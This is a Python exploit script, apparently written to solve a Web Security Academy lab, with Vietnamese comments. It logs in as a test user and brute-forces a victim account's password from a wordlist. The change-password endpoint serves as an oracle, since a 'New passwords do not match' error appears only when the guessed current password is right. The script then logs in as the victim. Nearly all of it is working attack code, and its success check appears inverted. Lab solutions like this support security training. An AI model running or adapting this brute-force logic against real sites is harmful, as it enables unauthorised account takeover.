# python authentication_solution_14.py -t https://0a2c000e045df884829f2e6a000600f5.web-security-academy.net/ -u wiener -p peter -vu carlos -P credentials\passwords.txt --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time
import base64
import hashlib
from urllib.parse import urlparse


class AuthenticationExploit:
    def __init__(self, target_url, username, password, victim_username, passwords, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.passwords = passwords
        self.victim_username = victim_username
        
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
    
    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        
        data = {
            "username": username,
            "password": password
        }
        
        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
    
        return res

    def logout(self, follow_redirects=False):
        logout_url = f"{self.url}/logout"

        res = self.session.get(logout_url, follow_redirects=follow_redirects)
        
        return res

    def open_file(self, path):
        try:
            with open(path, "r") as file:
                return [line.strip() for line in file.readlines()]
        except FileNotFoundError:
            print(f"[-] Không tìm thấy file: {path}")

    def change_password(self, password="dummy", follow_redirects=False):
        change_password_url = f"{self.url}/my-account/change-password"

        data = {
            "username": "carlos",
            "current-password": password,
            "new-password-1": "password1",
            "new-password-2": "password2"
        }

        res = self.session.post(change_password_url, data=data, follow_redirects=follow_redirects)
        is_correct = "New passwords do not match" not in res.text
        print(f"[-] DEBUG: {is_correct}")
        
        return is_correct

    def brute_force_password(self, follow_redirects=False):
        file_passwords = self.open_file(path=self.passwords)

        for password in file_passwords:
            print(f"[-] DEBUG: {password}")
            results = self.change_password(password=password, follow_redirects=follow_redirects)
            if results == False:   # Không có "New passwords do not match" → password đúng
                return password
        
        return None   # Chỉ return None sau khi hết wordlist
    
    def exploit(self):
        self.login(username=self.username, password=self.password, follow_redirects=False)
        password = self.brute_force_password()
        
        if not password:
            return

        res = self.login(username=self.victim_username, password=password, follow_redirects=False)
        if res.status_code == 302:
            self.login(username=self.victim_username, password=password, follow_redirects=True)
            print(f"[*] Solved lab!")

def main():
    parser = argparse.ArgumentParser(description="Lab: Password brute-force via password change")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-vu", "--victim-username", required=True, help="Victim username (carlos)")
    parser.add_argument("-P", "--passwords", required=True, help="Password wordlist")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(args.target, args.username, args.password, args.victim_username, args.passwords, args.proxy)
    exploit_bot.exploit()

if __name__ == "__main__":
    main()